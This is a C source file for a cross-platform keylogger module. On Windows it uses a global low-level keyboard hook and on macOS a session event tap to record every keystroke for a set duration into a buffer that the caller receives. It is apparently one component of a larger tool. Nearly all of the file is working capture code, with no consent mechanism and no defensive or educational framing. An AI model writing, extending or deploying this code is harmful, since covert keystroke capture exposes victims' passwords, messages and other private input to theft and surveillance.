#include "keylog.h"

#include <stdbool.h>
#include <stdio.h>
#include <string.h>

/** Capture buffer size. */
enum {
    KEYLOG_BUFFER_MAX = 4096,
    KEYLOG_TOKEN_MAX = 16,
    KEYLOG_SLEEP_MS = 10,
    KEYLOG_VK_A = 0x41,
    KEYLOG_VK_Z = 0x5A,
    KEYLOG_MS_PER_SECOND = 1000
};

typedef struct keylog_state_s {
    char buffer[KEYLOG_BUFFER_MAX];
    size_t length;
} keylog_state_s;

/*
 * Documented exception (§11 of the standards): Win32/macOS keyboard hook
 * callbacks receive no user context, so a single static state is required.
 */
static keylog_state_s s_keylog_state;

static void keylog_reset(void) {
    memset(&s_keylog_state, 0, sizeof(s_keylog_state));
}

static bool keylog_append(const char *token) {
    if (token == NULL) {
        return false;
    }

    const size_t token_len = strlen(token);
    if (token_len == 0U) {
        return true;
    }
    if (s_keylog_state.length + token_len >= (size_t)KEYLOG_BUFFER_MAX) {
        return false;
    }

    memcpy(&s_keylog_state.buffer[s_keylog_state.length], token, token_len);
    s_keylog_state.length += token_len;
    s_keylog_state.buffer[s_keylog_state.length] = '\0';
    return true;
}

#ifdef _WIN32

#include <windows.h>

static bool keylog_token_from_vk(DWORD vk_code, char *out, size_t out_len) {
    if (out == NULL || out_len == 0U) {
        return false;
    }

    int written = -1;
    if (vk_code >= (DWORD)KEYLOG_VK_A && vk_code <= (DWORD)KEYLOG_VK_Z) {
        written = snprintf(out, out_len, "%c", (int)vk_code);
    } else if (vk_code == (DWORD)VK_SPACE) {
        written = snprintf(out, out_len, "%s", "[SPACE]");
    } else if (vk_code == (DWORD)VK_RETURN) {
        written = snprintf(out, out_len, "%s", "[ENTER]");
    } else if (vk_code == (DWORD)VK_BACK) {
        written = snprintf(out, out_len, "%s", "[BACKSPACE]");
    } else if (vk_code == (DWORD)VK_TAB) {
        written = snprintf(out, out_len, "%s", "[TAB]");
    } else {
        written = snprintf(out, out_len, "[%lu]", vk_code);
    }

    return written >= 0 && (size_t)written < out_len;
}

static LRESULT CALLBACK keylog_windows_proc(int code, WPARAM wparam, LPARAM lparam) {
    if (code == HC_ACTION && wparam == (WPARAM)WM_KEYDOWN) {
        const KBDLLHOOKSTRUCT *event = (const KBDLLHOOKSTRUCT *)lparam;
        char token[KEYLOG_TOKEN_MAX] = {0};
        if (event != NULL && keylog_token_from_vk(event->vkCode, token, sizeof(token))) {
            (void)keylog_append(token);
        }
    }

    return CallNextHookEx(NULL, code, wparam, lparam);
}

static const char *keylog_start_windows(uint32_t duration_seconds) {
    HHOOK hook = SetWindowsHookEx(WH_KEYBOARD_LL, keylog_windows_proc, NULL, 0);
    if (hook == NULL) {
        return "[keylog: SetWindowsHookEx failed]";
    }

    const ULONGLONG duration_ms = (ULONGLONG)duration_seconds * (ULONGLONG)KEYLOG_MS_PER_SECOND;
    const ULONGLONG end_time = GetTickCount64() + duration_ms;
    MSG message;

    while (GetTickCount64() < end_time) {
        while (PeekMessage(&message, NULL, 0, 0, PM_REMOVE)) {
            DispatchMessage(&message);
        }
        Sleep((DWORD)KEYLOG_SLEEP_MS);
    }

    (void)UnhookWindowsHookEx(hook);
    return s_keylog_state.buffer;
}

#elif defined(__APPLE__)

#include <ApplicationServices/ApplicationServices.h>

static const char KEYLOG_MAC_MAP[] = "asdfhjklzcvbnmqwertyuiop";

static CGEventRef keylog_mac_proc(CGEventTapProxy proxy, CGEventType type, CGEventRef event,
                                  void *context) {
    (void)proxy;
    (void)context;

    if (type == kCGEventKeyDown && event != NULL) {
        const CGKeyCode keycode =
            (CGKeyCode)CGEventGetIntegerValueField(event, kCGKeyboardEventKeycode);
        char token[KEYLOG_TOKEN_MAX] = {0};

        if ((size_t)keycode < sizeof(KEYLOG_MAC_MAP) - 1U) {
            (void)snprintf(token, sizeof(token), "%c", KEYLOG_MAC_MAP[keycode]);
        } else {
            (void)snprintf(token, sizeof(token), "[%u]", (unsigned)keycode);
        }
        (void)keylog_append(token);
    }

    return event;
}

static const char *keylog_start_mac(uint32_t duration_seconds) {
    CFMachPortRef tap =
        CGEventTapCreate(kCGSessionEventTap, kCGHeadInsertEventTap, kCGEventTapOptionDefault,
                         CGEventMaskBit(kCGEventKeyDown), keylog_mac_proc, NULL);
    if (tap == NULL) {
        return "[keylog: enable Accessibility in System Preferences > "
               "Privacy]";
    }

    CFRunLoopSourceRef source = CFMachPortCreateRunLoopSource(NULL, tap, 0);
    if (source == NULL) {
        CFRelease(tap);
        return "[keylog: RunLoop creation failed]";
    }

    CFRunLoopAddSource(CFRunLoopGetCurrent(), source, kCFRunLoopCommonModes);
    CGEventTapEnable(tap, true);
    CFRunLoopRunInMode(kCFRunLoopDefaultMode, (CFTimeInterval)duration_seconds, false);

    CGEventTapEnable(tap, false);
    CFRunLoopRemoveSource(CFRunLoopGetCurrent(), source, kCFRunLoopCommonModes);
    CFRelease(source);
    CFRelease(tap);
    return s_keylog_state.buffer;
}

#else

static const char *keylog_start_other(uint32_t duration_seconds) {
    (void)duration_seconds;
    return "[keylog not supported on this platform]";
}

#endif

const char *keylog_start(uint32_t duration_seconds) {
    if (duration_seconds == 0U) {
        return "[keylog: invalid duration]";
    }

    keylog_reset();

#ifdef _WIN32
    return keylog_start_windows(duration_seconds);
#elif defined(__APPLE__)
    return keylog_start_mac(duration_seconds);
#else
    return keylog_start_other(duration_seconds);
#endif
}
